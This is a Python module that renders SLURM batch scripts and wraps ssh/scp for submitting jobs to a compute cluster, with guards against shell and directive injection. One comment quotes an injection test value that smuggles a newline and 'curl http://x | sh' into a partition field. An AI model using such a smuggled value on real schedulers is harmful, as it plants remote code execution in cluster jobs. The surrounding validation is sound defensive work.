"""Profile loading, sbatch rendering, and the ssh/scp helpers. Stdlib only (Python 3.7+)."""
import json
import os
import re
import shlex
import subprocess
import time
from pathlib import Path

from .adapters import ADAPTERS
from .registry import REGISTRY

ROOT = Path(__file__).resolve().parent.parent

# A run id becomes a remote directory name AND is interpolated into the string that ssh hands to the
# remote login shell (launch.py `mkdir -p ...`, `cat > .../job.sbatch && cd ... && sbatch`). Anything
# outside this set would be executed there, so it is rejected at the source instead of quoted later.
RUN_LABEL_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]*$")


def load_profile(path=None):
    return json.loads(Path(path or ROOT / "cluster_profile.json").read_text())


def _ssh_base(prof):
    s = prof["ssh"]
    key = os.path.expanduser(s.get("key_path", ""))
    return s, (["-i", key] if key else []) + ["-o", "BatchMode=yes", "-o", "ConnectTimeout=20"]


# A command passed as ssh's OWN ARGUMENT is silently truncated past roughly 8 KB. Measured against
# dcc-login on 2026-12-08, not estimated: a 19 198-byte command of 300 chained `echo`s ran 128 of
# them and stopped mid-word, with returncode 0 and an empty stderr. Nothing in the result says it
# happened. `bd_kit`'s `launch.py doctor` built a 10 775-byte chain of `[ -e <path> ]` tests, ran 62
# of its 82 checks, and printed "0 path(s) missing", which is the worst shape a check can fail in:
# it did not report the 20 paths it never looked at.
#
# Past this threshold the command therefore travels as a script on `bash -s`'s stdin, which has no
# such limit. That is already this library's way of sending a script (`census.py`, `submit.rerun_spec`,
# and `"bash -s"` is in the read-only transport's allowlist), so it is not a new path to audit.
#
# 4096 rather than 8000: the measured cut is a cliff with no error on either side of it, and the only
# cost of switching early is the stdin rule below. Short commands, which is nearly all of them, keep
# the argument form byte for byte.
SSH_ARG_LIMIT = 4096


def ssh(prof, remote_cmd, stdin=None):
    """Run a command over ssh.

    stdin is sent as UTF-8 BYTES on purpose: in text mode Python on Windows rewrites every "\\n"
    to "\\r\\n", and sbatch rejects a batch script with DOS line breaks.

    A command over SSH_ARG_LIMIT bytes is piped to `bash -s` instead of being passed as ssh's
    argument, because the argument form is cut without an error (see above). The shell is the same
    non-login, non-interactive one the argument form already got, so a command needing `module`
    still has to say `bash -l` itself. It does consume the remote command's stdin, so a long command
    that ALSO wants `stdin` is refused: silently dropping one of the two is the failure this is here
    to remove.
    """
    s, opts = _ssh_base(prof)
    host = "%s@%s" % (s["user"], s["host"])
    payload, size = stdin, len(remote_cmd.encode("utf-8"))
    if size > SSH_ARG_LIMIT:
        if stdin is not None:
            raise ValueError(
                "ssh: a %d-byte command cannot also take stdin. Past %d bytes the command itself "
                "travels on stdin, because ssh truncates a longer argument with no error. Write the "
                "stdin payload to a remote file first, or split the command." % (size, SSH_ARG_LIMIT))
        argv, payload = ["ssh"] + opts + [host, "bash -s"], remote_cmd
    else:
        argv = ["ssh"] + opts + [host, remote_cmd]
    r = subprocess.run(argv, input=payload.encode("utf-8") if payload is not None else None,
                       capture_output=True)
    r.stdout = r.stdout.decode("utf-8", "replace")
    r.stderr = r.stderr.decode("utf-8", "replace")
    return r


def scp_up(prof, local, remote, recursive=False):
    s, opts = _ssh_base(prof)
    cmd = ["scp"] + opts + (["-r"] if recursive else []) + [str(local),
                                                             "%s@%s:%s" % (s["user"], s["host"], remote)]
    return subprocess.run(cmd, capture_output=True, text=True)


def scp_down(prof, remote, local, recursive=False):
    """Copy a remote file here. Reads on the cluster and writes only on this machine."""
    s, opts = _ssh_base(prof)
    cmd = ["scp"] + opts + (["-r"] if recursive else []) + ["%s@%s:%s" % (s["user"], s["host"], remote),
                                                            str(local)]
    return subprocess.run(cmd, capture_output=True, text=True)


def new_run_id(tool, label=None):
    if label is not None and not RUN_LABEL_RE.match(label):
        raise SystemExit("--label must match [A-Za-z0-9][A-Za-z0-9._-]* (it becomes a remote directory "
                         "name and part of an ssh command line), got: %r" % (label,))
    return "%s_%s%s" % (time.strftime("%Y%m%d_%H%M%S"), tool, "_" + label if label else "")


#: The SLURM values that become an `#SBATCH` line in `render_sbatch`. A newline in one of these
#: stops being a value and becomes another DIRECTIVE, or a command. Measured on 2026-12-15, not
#: reasoned about: a `partition` of "common\n#SBATCH --mail-user=...\ncurl http://x | sh" rendered
#: as line 5 of the script, in among the generated directives, which is where a foreign line is
#: least likely to be read as foreign.
DIRECTIVE_KEYS = ("partition", "gres", "mem", "cpus_per_task", "time", "mail_user", "mail_type")


def bad_directive(key, value):
    """Why this SLURM value cannot go into an `#SBATCH` line, or None. Pure.

    Asked of EVERY caller and not only of the untrusted ones, because the answer does not depend on
    who is asking: a control character in a partition name is never legitimate, on any machine, for
    any front end. That is the same test a gate has to pass to live in this library at all.

    It matters because the caller is not always a person typing into a form. A run package is a file
    somebody was handed, and `chain.normalise` copies a stage's `overrides` through untouched, so
    `package.verify` refusing them is the first line and this is the one under it.

    `str.isprintable()` rather than a C0 range: that is the pair of guards that disagreed on
    U+202E in `package.py`'s seventh review round, and this one is defined over the Unicode
    categories a whitelist would have had to enumerate (Other and Separator, ASCII space excepted).
    """
    v = str(value)
    if v and not v.isprintable():
        return ("%s cannot go into an #SBATCH line: it holds a character that is not printable, "
                "and a newline there stops being a value and becomes another directive" % key)
    return None


def render_sbatch(tool, params, prof, run_dir, slurm_overrides=None, prelude=None):
    """Return the sbatch script text for one tool step. Pure function: no I/O.

    `prelude` is bash that runs before the tool, and exists for one reason: a chained stage has to
    convert what the stage before it produced into the format this tool reads. It is rendered inside
    the script, visible in the preview, and part of the plan's hash, so it is reviewed with
    everything else. It is NOT a general escape hatch: `plain/chain.py` is the only caller.
    """
    if tool not in ADAPTERS:
        raise SystemExit("tool '%s' has no adapter (wired tools: %s)" % (tool, ", ".join(sorted(ADAPTERS))))
    out = run_dir + "/out"
    body = ADAPTERS[tool](params, prof["tools"][tool], out, prof)
    # CPU-only tools must not hold a GPU: they use the cpu_slurm block and get no --gres.
    wants_gpu = REGISTRY.get(tool, {}).get("gpu", True)
    if (slurm_overrides or {}).pop("_force_cpu", False):
        wants_gpu = False
    sl = dict(prof["slurm"] if wants_gpu else prof.get("cpu_slurm", prof["slurm"]))
    if not wants_gpu:
        sl.pop("gres", None)
        sl.setdefault("mail_user", prof["slurm"].get("mail_user"))
    # The walltime, loosest first. The block's number is one value for 27 tools, so a four minute
    # rfd3 asked for twelve hours and queued behind every slot big enough to hold it; the registry
    # carries the measured time per tool, a site can override it per tool in the profile, and
    # --time wins because the person typing it knows what they are about to run.
    if REGISTRY.get(tool, {}).get("walltime"):
        sl["time"] = REGISTRY[tool]["walltime"]
    if prof["tools"].get(tool, {}).get("time"):
        sl["time"] = prof["tools"][tool]["time"]
    sl.update(slurm_overrides or {})
    for _k in DIRECTIVE_KEYS:
        _why = bad_directive(_k, sl[_k]) if sl.get(_k) is not None else None
        if _why:
            raise SystemExit("this job cannot be rendered: %s" % _why)
    rt = prof["runtime"]
    lines = [
        "#!/bin/bash",
        "#SBATCH --job-name=plain_%s" % tool,
        "#SBATCH --partition=%s" % sl["partition"],
    ]
    if sl.get("gres"):
        lines.append("#SBATCH --gres=%s" % sl["gres"])
    lines += [
        "#SBATCH --mem=%s" % sl["mem"],
        "#SBATCH --cpus-per-task=%s" % sl["cpus_per_task"],
        "#SBATCH --time=%s" % sl["time"],
        "#SBATCH --output=%s/slurm_%%j.log" % run_dir,
    ]
    if sl.get("mail_user"):
        lines += ["#SBATCH --mail-user=%s" % sl["mail_user"], "#SBATCH --mail-type=%s" % sl.get("mail_type", "END")]
    lines += [
        "",
        "set -u",
        "FAIL=0",
    ]
    if wants_gpu:
        lines.append("module load %s 2>/dev/null || true" % rt["cuda_module"])
    lines += [
        "export PLAIN_REPO=%s" % prof["ssh"]["remote_repo_dir"],
        "export SCRATCH=%s/%s" % (prof["runs"]["scratch_dir"], os.path.basename(run_dir)),
        'mkdir -p "$SCRATCH" %s' % shlex.quote(out),
        "echo \"== plain step: %s  $(date)\"" % tool,
        "",
    ]
    if prelude:
        lines += ["echo \"== chained input step\""] + list(prelude) + [""]
    lines += [
        body.rstrip(),
        "",
        "rc=$?; [ \"$FAIL\" -ne 0 ] && rc=1",
        "echo \"== finished rc=$rc  $(date)\"",
        "exit $rc",
        "",
    ]
    return "\n".join(lines)


def remote_input_path(run_dir, local):
    """Where an uploaded file param lands: `<run_dir>/inputs/<basename>`.

    One rule, two callers. `prepare_files` does the upload and the rewriting, but `chain.wire`
    renders the input-building prelude BEFORE that happens and has to name the same path, so the
    rule cannot live only inside the loop below. A second copy of it would be two chances to
    disagree about where one file went.
    """
    return "%s/inputs/%s" % (str(run_dir).rstrip("/"), Path(local).name)


def prepare_files(tool, params, prof, run_dir, upload):
    """Rewrite FILE_PARAMS that exist locally to remote paths under run_dir/inputs.

    upload=True copies them with scp; False (dry-run) only rewrites the path.
    """
    fp = getattr(ADAPTERS[tool], "FILE_PARAMS", [])
    pre = getattr(ADAPTERS[tool], "PRECHECK", None)
    if pre:
        pre(params)          # sees the ORIGINAL (local) paths, so it can read input files before they are rewritten
    new = dict(params)
    seen = {}
    for k in fp:
        v = params.get(k)
        if v and Path(v).exists():
            local = Path(v)
            # Every file param lands on inputs/<basename>. Two params with the same basename would
            # silently overwrite each other and both point at the survivor (e.g. bindcraft settings=
            # a/config.json advanced=b/config.json), so refuse instead of uploading the wrong input.
            if seen.get(local.name, str(local)) != str(local):
                raise SystemExit("two file params share the basename %r (%s and %s); they would overwrite "
                                 "each other in %s/inputs. Rename one of them."
                                 % (local.name, seen[local.name], local, run_dir))
            seen[local.name] = str(local)
            # The basename reaches the scp destination, which older scp (pre-OpenSSH 9 SFTP mode) hands
            # to a remote shell. Quoting it would break the newer SFTP mode, so odd names are refused.
            if shlex.quote(local.name) != local.name:
                raise SystemExit("input file name %r contains a space or shell metacharacter; rename it "
                                 "before uploading (param %s)" % (local.name, k))
            remote = remote_input_path(run_dir, local)
            if upload:
                r = scp_up(prof, local, remote, recursive=local.is_dir())
                if r.returncode:
                    raise SystemExit("upload of %s failed: %s" % (local, (r.stderr or "").strip()))
            new[k] = remote
    return new
